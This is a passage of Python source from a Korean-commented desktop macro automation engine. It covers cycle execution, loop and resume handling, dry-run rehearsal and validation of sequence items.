            if cycle_index is not None and 0 <= cycle_index < len(self.cycles):
                self._bind_cycle_window(self.cycles[cycle_index])
            self._single_action_test = True
            self.is_running = True
            self._corner_armed, self._corner_since = False, None
            if pyautogui.FAILSAFE and self._input_needs_corner_watch([test_act]):
                threading.Thread(target=self._corner_watch_loop, args=(test_done, self._run_generation),
                                 daemon=True).start()
            if self.update_status:
                self.update_status(f"🧪 '{name}' 1회 시험 실행 중")
            self._ai_steered = None      # 시험 실행은 사람이 직접 누른 것 - 지난 실행의 'AI가 길을 정함'을 끌고 오지 않는다
            # 여기만 일부러 _run_action_with_retry가 아니다. 테스트 버튼은 "이 액션이 지금
            # 어떻게 동작하는지"를 눈으로 보려고 누르는 것인데, 재시도가 끼면 실패해도
            # 몇 초씩 조용히 기다렸다 다시 실행해버려서 정작 보려던 1회 동작이 안 보인다.
            self._execute_single_action(test_act)
            if not self.is_running:
                return {"status": "stopped"}        # 모서리 비상 정지나 정지 버튼 - 상태 메시지는 이미 나갔다
            if self.update_status:
                self.update_status(f"🧪 '{name}' 시험 실행을 마쳤습니다.")
            return {"status": "ok"}
        except MacroTriggerException:
            # find_click의 "못 찾으면 정지" 등 - 이미 상태 메시지가 나갔다.
            return {"status": "stopped"}
        except Exception as e:
            self._log_and_notify(f"'{name}' 시험 실행 실패", e)
            return {"status": "error", "message": str(e)}
        finally:
            test_done.set()
            self._wait_for_failsafe_record()
            self.is_running = False
            self._single_action_test = False
            try:
                self._close_managed_browser()
            except Exception as exc:
                self._log_and_notify("관리형 브라우저 테스트 종료 실패", exc)
            self._current_bound_hwnd, self._current_bound_window_rect = prev_binding

    def _execute_cycle_logic_body(self, c_idx, of_item=False):
        if c_idx >= len(self.cycles): return
        cycle = self.cycles[c_idx]
        current_actions = []
        current_action_raw_indices = []
        for raw_index, step in enumerate(cycle.get("actions", [])):
            if isinstance(step, str):
                continue # Skip raw strings if legacy conversion failed somehow

            if not step_is_enabled(step):
                # 사용자가 "잠깐 꺼둔" 스텝. 실행만 건너뛰고 데이터는 그대로 남는다 - 예전엔
                # 블록 모드에서 블록을 비활성화하면 동기화 때 스텝 자체가 빠져버려서, 고급 모드에
                # 갔다 오는 것만으로 영영 사라졌다(되돌리기도 불가). 없는 필드 = 활성이므로
                # 이 필드를 모르는 옛 저장 파일도 그대로 동작한다.
                # 주의: _raw_step_index_to_a_idx가 이 필터를 그대로 흉내내야 한다("특정 액션부터
                # 시작"의 raw→filtered 인덱스 변환) - 한쪽만 고치면 조용히 어긋난다.
                continue

            if step.get("type") == "trigger_end":
                # Pure structural marker block mode writes to know where a trigger's
                # nested body ends when reconstructing blocks from saved steps. It
                # has no execution meaning at all - skip it entirely.
                continue

            if step.get("type") in ("record_group_start", "record_group_end"):
                # Same idea as trigger_end, for a split screen-recording's group container
                # (see split_record_action) - purely structural, no execution meaning.
                continue

            if step.get("type") == "trigger":
                # Display defaults belong to the runtime projection, not the persisted step.
                # Mutating an unnamed legacy/script step here made merely running it mark the
                # macro dirty.
                runtime_step = dict(step)
                if "name" not in runtime_step:
                    runtime_step["name"] = "조건 대기"
                current_actions.append(runtime_step)
                current_action_raw_indices.append(raw_index)
                continue

            if step.get("type") == "variable_edit":
                # A stand-alone variable change step (no condition/wait involved) -
                # used by block mode's "변수 설정/증감" blocks. See _apply_var_edit.
                runtime_step = dict(step)
                if "name" not in runtime_step:
                    runtime_step["name"] = "변수 조작"
                current_actions.append(runtime_step)
                current_action_raw_indices.append(raw_index)
                continue

            aid = step.get("action_id")
            if aid in self.actions:
                act = dict(self.actions[aid])
                act["interval"] = step.get("interval", 1.0)
                act["interval_unit"] = step.get("interval_unit", "s")
                act["interval_mode"] = step.get("interval_mode", "fixed")
                act["interval_min"] = step.get("interval_min", 0.5)
                act["interval_max"] = step.get("interval_max", 2.0)
                act["interval_min_unit"] = step.get("interval_min_unit", "s")
                act["interval_max_unit"] = step.get("interval_max_unit", "s")
                act["loop_mode"] = step.get("loop_mode", "count")
                act["loop_count"] = step.get("loop_count", 1)
                act["loops"] = step.get("loop_count", 1) # for backward compatibility in execution
                act["loop_duration"] = step.get("loop_duration", 60.0)
                act["loop_duration_unit"] = step.get("loop_duration_unit", "s")
                # 수열(sequence) 대기 모드용 필드도 스텝에서 복사한다. 안 그러면
                # _calculate_action_wait_time이 기본값(seq_start=0, seq_step=0)으로 떨어져
                # "수열" 대기가 실행 시 항상 0이 된다 (버려질 뻔한 worktree 커밋 2fbb4e9에서 발견).
                act["sequence_type"] = step.get("sequence_type", "arithmetic")
                act["seq_start"] = step.get("seq_start", 0.0)
                act["seq_step"] = step.get("seq_step", 0.0)
                act["seq_custom"] = step.get("seq_custom", "")
                # fx 대기도 사이클 스텝의 설정이다. 액션 풀에는 이 값이 없으므로 여기서
                # 옮기지 않으면 계산기가 빈 수식을 받아 매번 고정 대기로 물러난다.
                act["interval_expression"] = step.get("interval_expression", "")
                act["interval_expr_unit"] = step.get("interval_expr_unit")
                current_actions.append(act)
                current_action_raw_indices.append(raw_index)

        # **일부만 끊겨도 말해 준다.** 아래 "하나도 못 돌린다" 안내는 사이클이 통째로
        # 비었을 때만 뜬다. 5개 중 2개가 없는 액션을 가리키면 매크로는 3개만 하고
        # 정상 종료하는데, 실행 로그에는 아무 말이 없다 - 사용자에게는 "왜 중간이
        # 빠지지"만 남고 무엇을 의심해야 할지 모른다. 전부 끊긴 경우와 원인도 고칠
        # 곳도 똑같으므로 같이 말해야 한다.
        #
        # 되돌리기가 이 상태를 실제로 만든다: 액션을 만들어 사이클에 넣은 뒤 액션 탭에서
        # Ctrl+Z를 누르면 액션만 사라지고 스텝은 남는다(탭별 되돌리기라 서로를 모른다).
        if current_actions:
            끊긴참조 = [s for s in (cycle.get("actions") or [])
                     if isinstance(s, dict) and s.get("action_id")
                     and s["action_id"] not in self.actions and step_is_enabled(s)]
            if 끊긴참조:
                이름들 = ", ".join(dict.fromkeys(
                    str(s.get("name") or s["action_id"]) for s in 끊긴참조[:3]))
                self._warn_step(
                    f"사이클 '{cycle.get('name', '')}'의 {len(끊긴참조)}곳이 "
                    f"**삭제된 액션**과 연결되어 건너뜁니다 ({이름들})",
                    LookupError(str([s.get("action_id") for s in 끊긴참조[:5]])),
                    once_key=f"dangling_steps:{c_idx}:{len(끊긴참조)}")

        if not current_actions:
            # **왜 할 것이 없는지 말해 준다.** 사이클에 스텝은 있는데 하나도 못 돌리면
            # 매크로는 "완료"로 끝나는데 아무 일도 안 한 것이다 - 사용자는 무엇을
            # 의심해야 할지도 모른다. 가장 흔한 원인 둘(끊긴 참조·전부 꺼둠)을 갈라 말한다.
            원본스텝 = [s for s in (cycle.get("actions") or []) if isinstance(s, dict)]
            끊긴참조 = [s for s in 원본스텝
                     if s.get("action_id") and s["action_id"] not in self.actions]
            꺼둔것 = [s for s in 원본스텝 if not step_is_enabled(s)]
            if self.update_status and 원본스텝:
                이유 = ""
                if 끊긴참조:
                    이유 = f" {len(끊긴참조)}곳이 **삭제된 액션**과 연결되어 있습니다."
                elif 꺼둔것:
                    이유 = f" 액션 {len(꺼둔것)}개가 모두 꺼진 상태입니다."
                self.update_status(
                    f"⚠️ 사이클 '{cycle.get('name', '')}'에서 실행할 것이 없습니다.{이유}")
            return

        # 특정 액션부터 시작 - start_macro가 세팅해둔 좌표를, 이 사이클의 몸통이 맨 처음
        # 호출될 때 딱 한 번만 소비한다("한 번 쓰면 즉시 비움"이라 이 사이클이 시퀀스에
        # 다시 나오거나 스스로 반복(loop_mode count/duration)해도 두 번째부터는 무시된다).
        # c_idx가 지정된 사이클과 다르면(다른 사이클이 먼저 실행되는 경우) 여기선 아무 효과가
        # 없다 - _macro_loop의 resume_skip_index가 그 사이클 자체는 이미 건너뛰어준다.
        # 전체 실행 항목의 사이클만 소비한다 - 먼저 끼어든 트리거의 사이클이 써 버리면 처음부터 다시 돈다.
        takes_resume = of_item or self._stop_frame is None
        start_action_active = (
            takes_resume and
            getattr(self, '_start_action_a_idx', None) is not None and
            c_idx == getattr(self, '_start_action_cycle_index', None)
        )
        target_a_idx = self._start_action_a_idx if start_action_active else None
        target_more = dict(self._resume_step_more) if start_action_active else {}
        target_name = self._resume_step_name if start_action_active else ""
        if start_action_active:
            self._start_action_a_idx = None
            self._start_action_cycle_index = None
        action_skip_pending = start_action_active

        # .json 파일로는 모르는 방식이나 글자로 적힌 숫자("3")도 들어온다. 예전엔 모르는 방식이면 끝없이 돌고 "3"이면 오류로
        # 멈췄다. 전체 실행 항목의 반복과 똑같이: 숫자로 읽히면 쓰고, 아니면 까닭을 말하고 건너뛴다.
        act_loop_mode = cycle.get("loop_mode") or "once"
        act_loop_count, act_loop_duration = 1, 1.0
        try:
            if act_loop_mode not in ("once", "count", "duration", "for_each"):
                raise ValueError(str(act_loop_mode))
            if act_loop_mode == "count":
                act_loop_count = float(cycle.get("loop_count", 1))
                if act_loop_count == int(act_loop_count):
                    act_loop_count = int(act_loop_count)
            elif act_loop_mode == "duration":
                act_loop_duration = float(cycle.get("loop_duration", 1.0)) * unit_to_seconds_multiplier(
                    cycle.get("loop_duration_unit", "s"))
                if not math.isfinite(act_loop_duration):
                    raise ValueError(str(cycle.get("loop_duration")))
        except (TypeError, ValueError, OverflowError) as exc:
            self._warn_step(f"사이클 '{cycle.get('name', '')}'의 반복 설정이 잘못되어 건너뜁니다", exc,
                            once_key=f"cycle_badloop_{c_idx}")
            return

        # 🔁 목록마다 반복. 목록은 **바퀴를 돌기 전에 한 번만** 읽는다 - 도는 도중에
        # 그 변수가 바뀌어도(목록 자체를 다시 채우는 매크로는 흔하다) 이번 반복의 대상은
        # 시작할 때의 것으로 고정된다. 안 그러면 몇 바퀴를 돌지가 도중에 달라진다.
        for_each_items = None
        if act_loop_mode == "for_each":
            for_each_items = self._for_each_items(cycle)
            if self.dry_run and not for_each_items:
                # 리허설은 화면을 읽지 않으므로 목록을 채우는 액션(OCR·파일 목록·명령
                # 결과)이 아직 안 돈 상태다. 그때 0바퀴로 끝내면 **사이클 안이 통째로
                # 안 보여서** 정작 확인하려던 흐름을 못 본다. 한 바퀴만 보여주고 말한다 -
                # 어느 단계가 목록을 채우는지와 실제 실행에서는 항목마다 돈다는 것도(처음 쓰는 사람 시험 9차).
                list_var = str(cycle.get("for_each_var") or "").strip()
                filler = (getattr(self, "_rehearsal_fillers", None) or {}).get(list_var)
                why = (f"'{filler}' 액션이 실제 실행에서 채웁니다" if filler
                       else "지금은 비어 있습니다")
                self._emit_dry_run(
                    "log", f"🔁 목록 '{list_var}'은(는) {why} — 리허설에서는 한 회차만 표시하고, "
                           f"실제 실행에서는 항목마다 한 회차씩 실행됩니다")
                for_each_items = ["(리허설: 목록이 아직 비어 있어 한 회차만 표시합니다)"]
            elif self.dry_run:
                shown = ", ".join(for_each_items[:5]) + (f" 외 {len(for_each_items) - 5}개" if len(for_each_items) > 5 else "")
                self._emit_dry_run(
                    "log", f"🔁 목록 '{cycle.get('for_each_var')}' {len(for_each_items)}회차: {shown}")
            if for_each_items is None:
                return   # 목록을 못 읽었다. 이유는 _for_each_items가 이미 말했다.
            if not for_each_items:
                # 빈 목록은 0바퀴가 맞다. 다만 조용히 넘어가면 "왜 아무 일도 안 했지"가 된다.
                self._note_for_each_skip(
                    cycle, f"🔁 '{cycle.get('for_each_var')}' 목록이 비어 있어 이 사이클을 건너뜁니다.")
                return
            if self.update_status:
                self.update_status(
                    f"🔁 목록 {len(for_each_items)}개를 하나씩 실행합니다"
                    f" ('{cycle.get('name', '')}').")

        cycle_start_time = self._now()
        cycle_run_count = 0
        resume = getattr(self, "_resume_cycle_run", None)
        if resume is not None and takes_resume and resume[0] == c_idx:
            self._resume_cycle_run = None        # 이어 가는 첫 사이클에서 한 번만 쓴다
            if act_loop_mode in ("for_each", "count", "once") and resume[1] > 0:
                cycle_run_count = resume[1]
                if self.update_status and act_loop_mode != "once":
                    unit = "항목" if act_loop_mode == "for_each" else "회차"
                    self.update_status(f"⏯ '{cycle.get('name', '')}'을(를) {cycle_run_count + 1}번째 {unit}부터 계속합니다.")
        progress_total = (len(for_each_items) if act_loop_mode == "for_each"
                          else act_loop_count if act_loop_mode == "count" else None)
        # 📊 상태 바의 "1,234 / 3,000 · 남은 시간 약 52분"(4차 점검 D7). 이 사이클이 시작할 때(이어 가면 그 자리)부터 잰다.
        self._loop_progress_now = None
        loop_t0, loop_n0 = self._now(), cycle_run_count

        while self.is_running:
            if of_item:
                self._stop_frame = {"mode": act_loop_mode, "row": cycle_run_count, "total": progress_total,
                                    "step": target_a_idx if action_skip_pending else None,
                                    "step_name": target_name if action_skip_pending else "", "phase": "before",
                                    **(target_more if action_skip_pending else {})}
            if not self.dry_run:
                if progress_total and progress_total >= 2:
                    self._loop_progress_now = {"done": cycle_run_count, "total": progress_total,
                                               "t0": loop_t0, "n0": loop_n0,
                                               "unit": "항목" if act_loop_mode == "for_each" else "회차"}
            self._check_global_duration()
            if act_loop_mode == "duration" and self._now() - cycle_start_time >= act_loop_duration:
                break
            if act_loop_mode == "count" and cycle_run_count >= act_loop_count:
                break
            if act_loop_mode == "once" and cycle_run_count >= 1:
                break
            if act_loop_mode == "for_each":
                if cycle_run_count >= len(for_each_items):
                    break
                # 항목을 **먼저** 담는다. 이 바퀴의 액션들이 ${항목}으로 꺼내 쓴다.
                self._apply_for_each_item(cycle, for_each_items, cycle_run_count)
            if self.dry_run:
                self._dry_run_round_marker(
                    ("cycle", c_idx), cycle.get("name") or f"사이클 {c_idx + 1}", act_loop_mode, cycle_run_count,
                    len(for_each_items) if act_loop_mode == "for_each" else act_loop_count)

            # 사이클 반복 사이의 대기. 첫 바퀴 앞과 마지막 바퀴 뒤에는 넣지 않는다("사이"니까).
            # 이 사이클을 여러 번 반복시켜도 예전엔 각 바퀴가 곧바로 이어져서 쉴 틈이 없었다 -
            # 사이클 속성 창에 "반복 간 대기" 입력이 있었는데도 엔진이 그 값을 읽는 곳이
            # 아예 없었기 때문이다(_cycle_repeat_wait의 주석 참고).
            if cycle_run_count > 0 and not self.dry_run:
                repeat_wait = self._cycle_repeat_wait(cycle, cycle_run_count)
                if repeat_wait > 0:
                    if of_item and repeat_wait >= self.CHECKPOINT_MIN_SECONDS:
                        self._checkpoint_progress(force=True)
                    self._sleep_with_check(repeat_wait, self.use_antiban)
                    if not self.is_running:
                        break

            order_str = cycle.get("action_order_str", "")
            if order_str.strip():
                order_parts = order_str.split("-")
                order_indices = []
                for p in order_parts:
                    p = p.strip()
                    if p:
                        try:
                            idx = int(p) - 1
                            if 0 <= idx < len(current_actions):
                                order_indices.append(idx)
                        except ValueError:
                            pass
            else:
                order_indices = list(range(len(current_actions)))
                
            if not order_indices:
                order_indices = list(range(len(current_actions)))

            if action_skip_pending and target_a_idx not in order_indices:
                action_skip_pending = False
                if self.update_status:
                    self.update_status("⚠️ 지정한 액션이 이 사이클의 실행 순서에 없어 처음부터 시작합니다.")

            cycle_name = cycle.get("name", f"사이클 {c_idx+1}")
            total_cycles = len(self.cycles)

            cycle_break_requested = False
            # '1-2-1-3'처럼 같은 액션이 두 번 나오는 순서면 번호만으로는 어느 것인지 모른다 - 순서의 몇 번째인지로 찾는다.
            target_pos = target_more.get("pos")
            if not (isinstance(target_pos, int) and 0 <= target_pos < len(order_indices)
                    and order_indices[target_pos] == target_a_idx):
                target_pos = None
            for i, a_idx in enumerate(order_indices):
                if not self.is_running: break

                runs_done = 0
                if action_skip_pending:
                    if a_idx != target_a_idx or target_pos is not None and i != target_pos:
                        continue
                    action_skip_pending = False  # 목표 지점 도달 - 이후로는 다시 건너뛰지 않음
                    runs_done = target_more.get("runs", 0)

                curr_act = current_actions[a_idx]
                curr_name = curr_act.get("name", f"액션 {a_idx+1}")
                # 어디서 터졌는지 이름으로 말하려면 지금 무엇을 돌리는지 알아야 한다.
                # a_idx는 사이클 안에서의 자리라, 화면이 그 스텝을 바로 짚을 수 있다.
                # 액션 딕셔너리 자체에는 쓰지 않는다 - 그건 저장 파일로 흘러 들어간다.
                self._current_step = curr_act
                self._current_step_index = a_idx
                self._current_step_raw_index = current_action_raw_indices[a_idx]
                if of_item:
                    follow = order_indices[i + 1] if i + 1 < len(order_indices) else None
                    self._stop_frame = dict(
                        self._stop_frame, step=a_idx, step_name=curr_name, pos=i, action=curr_act, phase="before",
                        runs=runs_done, times=1, confirm=False,
                        next=None if follow is None else (follow, i + 1, current_actions[follow].get("name", f"액션 {follow + 1}")))

                prev_name = None
                if i > 0:
                    prev_act = current_actions[order_indices[i-1]]
                    prev_name = prev_act.get("name", f"액션 {order_indices[i-1]+1}")

                next_name = None
                if i < len(order_indices) - 1:
                    next_act = current_actions[order_indices[i+1]]
                    next_name = next_act.get("name", f"액션 {order_indices[i+1]+1}")

                self._report_execution_status(
                    cycle_name=cycle_name, cycle_index=c_idx, cycle_total=total_cycles,
                    prev_action_name=prev_name, curr_action_name=curr_name,
                    curr_action_progress=f"{i+1}/{len(order_indices)}", next_action_name=next_name,
                    execution_position=i,
                )

                # Pause here (before the step actually fires) and preview its target point, so the
                # user sees WHERE the next click will land before committing to it. Only coordinate
                # -bearing action types have a point to show; triggers/variable edits just pause.
                if self.step_mode:
                    # _resolve_action_coords를 거쳐야 상대 좌표 액션의 하이라이트가 실제로
                    # 클릭될 화면 위치에 찍힌다 (원시 상대값 그대로면 화면 왼쪽 위에 뜬다).
                    coords = self._resolve_action_coords(curr_act) if curr_act.get("type") not in ("trigger", "variable_edit") else []
                    highlight_xy = None
                    if coords:
                        highlight_xy = (int(coords[0][0]), int(coords[0][1]))
                    self._await_step_gate(highlight_xy, curr_name)
                    if not self.is_running:
                        break

                if curr_act.get("type") == "trigger":
                    try:
                        self._execute_trigger_block(curr_act)
                    except CycleBreakException:
                        cycle_break_requested = True
                        break # Break out of the action loop to end the cycle
                elif curr_act.get("type") == "variable_edit":
                    self._apply_var_edit(curr_act)
                else:
                    self._action_runs_done = runs_done
                    # 재시도 설정이 없으면 _execute_single_action을 그대로 부르므로 기존 동작과 같다.
                    try:
                        self._run_action_with_retry(curr_act)
                    except CycleBreakException:
                        cycle_break_requested = True
                        break  # 재시도 전부 실패 + "이 사이클 중단" 선택. 트리거의 break와 같은 처리.

                if of_item and self.is_running:
                    self._step_moves(phase="done")      # 여기까지 왔으면 이 액션은 끝났다

                # Re-push the status AFTER the step ran, so the 변수 관리 table shows the value
                # this step just produced. Without this the snapshot only ever goes out BEFORE a
                # step, i.e. the user always sees one step stale - and a variable edit that's the
                # last step of a cycle would never be reflected at all. Step mode only: on a
                # normal run nothing is watching closely enough for this to be worth the traffic.
                if self.step_mode and self.execution_status_callback:
                    self.execution_status["variables"] = dict(self.variables)
                    try:
                        self.execution_status_callback(self.execution_status)
                    except Exception as e:
                        self._log_and_notify("단계 후 상태 전송 실패", e, once_key="step_post_status")

                pending_stop = getattr(self, "pending_stop_level", None)
                if pending_stop == "action":
                    self.pending_stop_level = None
                    self.is_running = False
                    raise MacroTriggerException()
                
            if not self.is_running:
                break       # 도중에 멈춘 바퀴를 끝난 것으로 세면 이어 할 때 그 바퀴를 건너뛴다
            cycle_run_count += 1
            if of_item:
                # 이 바퀴는 끝났다. 단계는 비운다 - 남겨 두면 반복 사이 대기에서 멈췄을 때 다음 바퀴를 마지막 액션부터 한다.
                self._stop_frame = dict(self._stop_frame, row=cycle_run_count, step=None, step_name="", phase="before")
                self._checkpoint_progress()
            action_skip_pending = False  # 이 while-패스가 끝났으니 이후 반복(자기 반복이든 재등장이든)엔 다시 적용 안 함

            pending_stop = getattr(self, "pending_stop_level", None)
            if pending_stop == "cycle":
                self.pending_stop_level = None
                self.is_running = False
                raise MacroTriggerException()
            
            # The wait time logic that used to be here was moved to the Global Cycles execution loop (_macro_loop)
            if cycle_break_requested:
                break
    def _get_order_indices(self, order_string):
        order_parts = order_string.split("-")
        order_indices = []
        for p in order_parts:
            p = p.strip()
            if p:
                idx = int(p) - 1
                if 0 <= idx < len(self.cycles):
                    order_indices.append(idx)
        if not order_indices:
            order_indices = [0]
        return order_indices


    def _get_sequence_to_run(self):
        """Global execution order: prefer the new global_sequence; fall back to legacy global_cycles."""
        if self.global_sequence:
            return self.global_sequence
        seq = []
        for gc in self.global_cycles:
            item = dict(gc)
            item["type"] = "cycle"
            seq.append(item)
        return seq

    def _sequence_item_problem(self, item):
        """전체 실행 순서의 항목 하나가 **실제로 무언가를 하는지**. 된다면 None, 아니면 까닭.

        _macro_loop는 항목마다 이 조건들을 보고 어긋나면 `continue`로 건너뛴다. 그래서
        **항목이 전부 어긋나 있으면** 루프는 아무 일도 안 하면서 계속 돈다 - 화면엔 "실행 중"만
        남고 클릭은 한 번도 안 나간다. 시작 단계에서 "순서가 비었나"만 보던 탓에, 순서에 항목은
        있는데 **없는 사이클을 가리키는** 경우를 그대로 통과시켰다(실측: 사이클 번호 5·-1).
        손으로 고친 .json, AI가 쓴 매크로, 사이클을 지운 뒤에 실제로 난다.

        **_macro_loop의 건너뛰기 조건과 같아야 한다.** 한쪽만 고치면 시작은 막는데 루프는
        돌리거나, 시작은 통과시키는데 루프가 전부 건너뛴다(tests/test_sequence_runnable.py가
        두 쪽을 맞대어 본다)."""
        if not isinstance(item, dict):
            return "항목의 형식이 잘못됐습니다"
        item_type = item.get("type", "cycle")
        if item_type == "trigger":
            raw = item.get("condition_index")
            if self._reference_index(raw, len(self.conditions)) is None:
                return f"트리거가 없는 조건({raw}번)을 가리킵니다"
            return None
        if item_type != "cycle":
            return f"알 수 없는 항목 종류입니다({item_type})"
        raw_cycle_index = item.get("cycle_index", 0)
        try:
            c_idx = int(raw_cycle_index)
        except (TypeError, ValueError, OverflowError):
            c_idx = -1
        if (isinstance(raw_cycle_index, bool)
                or (isinstance(raw_cycle_index, float) and raw_cycle_index != c_idx)
                or not 0 <= c_idx < len(self.cycles)):
            return f"없는 사이클({raw_cycle_index}번)을 가리킵니다"
        loop_mode = item.get("loop_mode", "once")
        if loop_mode not in ("once", "count", "duration"):
            return f"반복 방식이 잘못됐습니다({loop_mode})"
        if loop_mode == "count":
            try:
                count = float(item.get("loop_count", 1))
            except (TypeError, ValueError):
                count = math.nan
            if not math.isfinite(count) or count <= 0:
                return "반복 횟수가 잘못됐습니다"
        elif loop_mode == "duration":
            try:
                duration = (float(item.get("loop_duration", 60.0))
                            * unit_to_seconds_multiplier(item.get("loop_duration_unit", "s")))
            except (TypeError, ValueError):
                duration = math.nan
            if not math.isfinite(duration) or duration <= 0:
                return "반복 시간이 잘못됐습니다"
        return None

    def _raw_step_index_to_a_idx(self, cycle, raw_idx):
        """프론트엔드가 보내는 cycle["actions"][raw_idx](구조 마커 포함 원본 배열 기준)를
        _execute_cycle_logic_body가 실제로 도는 current_actions[](trigger_end/
        record_group_start/end를 걸러낸 배열) 기준 인덱스로 변환한다. raw_idx가 구조
        마커를 가리키거나 범위를 벗어나면 None(=시작점 지정 불가)을 반환한다."""
        kept = 0
        for i, step in enumerate(cycle.get("actions", [])):
            if isinstance(step, str):
                continue
            if not step_is_enabled(step):      # _execute_cycle_logic_body의 필터와 반드시 동일하게
                continue
            if step.get("type") == "trigger_end":
                continue
            if step.get("type") in ("record_group_start", "record_group_end"):
                continue
            if step.get("type") in ("trigger", "variable_edit"):
                if i == raw_idx:
                    return kept
                kept += 1
                continue
            aid = step.get("action_id")
            if aid in self.actions:
                if i == raw_idx:
                    return kept
                kept += 1
        return None

    def _new_global_execution_state(self, cycles_to_run=None, run_count=0):
        """Build a validated top-level loop state for initial runs and restarts."""
        mode = self.global_loop_mode
        if mode not in ("infinite", "count", "duration"):
            self._warn_step(
                "전체 반복 방식이 잘못됐습니다",
                ValueError(str(mode)),
                once_key=f"global_loop_badmode_{mode}")
            return None

        loop_val = 0.0
        self._active_global_duration_seconds = None
        if mode == "count":
            raw_value = self.global_loop_count
            try:
                loop_val = float(raw_value)
            except (TypeError, ValueError, OverflowError):
                loop_val = math.nan
            if not math.isfinite(loop_val) or loop_val <= 0:
                self._warn_step(
                    "전체 반복 횟수가 잘못됐습니다",
                    ValueError(str(raw_value)),
                    once_key=f"global_loop_badcount_{raw_value}")
                return None
            # Preserve already-valid JSON numbers so running an integer-valued setting does not
            # change its fingerprint solely from 3 -> 3.0. Numeric strings from old/hand-edited
            # files are still migrated as the existing execution contract requires.
            if isinstance(raw_value, str):
                self.global_loop_count = loop_val
        elif mode == "duration":
            raw_value = self.global_loop_duration
            try:
                duration_value = float(raw_value)
                loop_val = duration_value * unit_to_seconds_multiplier(
                    getattr(self, "global_loop_duration_unit", "s"))
            except (TypeError, ValueError, OverflowError):
                duration_value = math.nan
                loop_val = math.nan
            if not math.isfinite(loop_val) or loop_val <= 0:
                self._warn_step(
                    "전체 반복 시간이 잘못됐습니다",
                    ValueError(str(raw_value)),
                    once_key=f"global_loop_badduration_{raw_value}")
                return None
            if isinstance(raw_value, str):
                self.global_loop_duration = duration_value
            self._active_global_duration_seconds = loop_val

        return {
            "cycles_to_run": (self._get_sequence_to_run()
                              if cycles_to_run is None else cycles_to_run),
            "run_count": run_count,
            "start_time": self._now(),
            "loop_mode": mode,
            "loop_val": loop_val,
            "is_temp": False,
        }

    def _macro_loop(self):
        self.state_stack = []
        # start_macro가 세팅해둔 "중단 지점부터 재개" 좌표를 여기서 한 번만 꺼내 쓴다(다음
        # start_macro 호출 전까지 재사용되지 않도록 즉시 비움). resume_pass_active는 정확히
        # "이번 스레드 최초의 for 루프 통과 한 번"에만 건너뛰기를 적용하기 위한 플래그다 -
        # 재시작/사이클 순서변경 예외가 나면 아래 except 블록에서 바로 꺼버려서, 엉뚱한
        # (임시이거나 새로 초기화된) 시퀀스에 이전 재개 인덱스를 잘못 적용하는 일을 막는다.
        resume_skip_index = self._resume_skip_index
        self._resume_skip_index = None
        resume_pass_active = resume_skip_index is not None
        current_state = self._new_global_execution_state(
            run_count=self._resume_run_count if self._resume_run_count is not None else 0)
        self._resume_run_count = None
        resume_item_runs, self._resume_item_runs = self._resume_item_runs, 0
        if current_state is None:
            self.is_running = False
            return

        while self.is_running:
            try:
                # Check constraints
                mode = current_state["loop_mode"]
                if mode == "count":
                    if current_state["run_count"] >= current_state["loop_val"]:
                        if current_state["is_temp"] and len(self.state_stack) > 0:
                            current_state = self.state_stack.pop()
                            continue
                        else:
                            self._complete_run("정지했습니다 (설정한 전체 반복 횟수를 채움).")
                            break
                elif mode == "duration":
                    if self._now() - current_state["start_time"] >= current_state["loop_val"]:
                        if current_state["is_temp"] and len(self.state_stack) > 0:
                            current_state = self.state_stack.pop()
                            continue
                        else:
                            self._complete_run("정지했습니다 (설정한 전체 반복 시간에 도달).")
                            break

                pass_start_mono = time.perf_counter()
                if self.dry_run:
                    self._dry_run_round_marker(
                        ("global", len(self.state_stack)),
                        "변경된 순서" if current_state.get("is_temp") else "전체 반복",
                        current_state["loop_mode"], current_state["run_count"], current_state["loop_val"])

                for seq_idx, item in enumerate(current_state["cycles_to_run"]):
                    item_runs_done = 0
                    if resume_pass_active:
                        if seq_idx < resume_skip_index:
                            continue
                        resume_pass_active = False  # 재개 지점 도달 - 이후로는 다시 안 건너뜀
                        item_runs_done = resume_item_runs
                    if not self.is_running: break
                    self._check_global_duration()
                    with self._stop_point_lock:
                        self.current_global_run_count = current_state["run_count"]
                        self._current_seq_item_index = seq_idx
                        self._current_state_is_temp = current_state.get("is_temp", False)
                        self._stop_item_runs = item_runs_done
                        self._stop_frame = self._pending_resume_frame(item)
                        self._trigger_item_acted = False
                    self._checkpoint_progress(force=True)

                    if not isinstance(item, dict):
                        self._warn_step(
                            "전체 실행 항목의 데이터 형식이 잘못됐습니다",
                            ValueError(bad_value_note(item)),
                            once_key=f"global_item_badshape_{type(item).__name__}")
                        continue
                    item_type = item.get("type", "cycle")

                    if item_type == "trigger":
                        raw_condition_index = item.get("condition_index")
                        condition_index = self._reference_index(
                            raw_condition_index, len(self.conditions))
                        if condition_index is None:
                            self._warn_step(
                                "전체 실행 트리거의 조건 번호가 잘못됐습니다",
                                ValueError(str(raw_condition_index)),
                                once_key=f"sequence_trigger_badcondition_{raw_condition_index}")
                            continue
                        if item.get("is_background"):
                            continue  # already watched continuously by the background monitor thread
                        # RestartException/ChangeOrderException/MacroTriggerException raised inside
                        # propagate up to this function's own except clauses below.
                        if condition_index == raw_condition_index:
                            self._execute_sequence_trigger(item)
                        else:
                            normalized_item = dict(item)
                            normalized_item["condition_index"] = condition_index
                            self._execute_sequence_trigger(normalized_item)
                        continue
                    if item_type != "cycle":
                        self._warn_step(
                            "전체 실행 항목의 종류가 잘못됐습니다",
                            ValueError(str(item_type)),
                            once_key=f"global_item_badtype_{item_type}")
                        continue

                    gc = item
                    raw_cycle_index = gc.get("cycle_index", 0)
                    try:
                        c_idx = int(raw_cycle_index)
                    except (TypeError, ValueError, OverflowError):
                        c_idx = -1
                    if (isinstance(raw_cycle_index, bool)
                            or (isinstance(raw_cycle_index, float)
                                and raw_cycle_index != c_idx)
                            or not 0 <= c_idx < len(self.cycles)):
                        self._warn_step(
                            "전체 실행 항목의 사이클 번호가 잘못됐습니다",
                            ValueError(str(raw_cycle_index)),
                            once_key=f"global_item_badcycle_{raw_cycle_index}")
                        continue

                    gc_loop_mode = gc.get("loop_mode", "once")
                    if gc_loop_mode not in ("once", "count", "duration"):
                        self._warn_step(
                            "전체 실행 항목의 반복 방식이 잘못됐습니다",
                            ValueError(str(gc_loop_mode)),
                            once_key=f"global_item_badmode_{gc_loop_mode}")
                        continue
                    gc_loop_count = 1.0
                    gc_loop_duration = 0.0
                    if gc_loop_mode == "count":
                        raw_count = gc.get("loop_count", 1)
                        try:
                            gc_loop_count = float(raw_count)
                        except (TypeError, ValueError):
                            gc_loop_count = math.nan
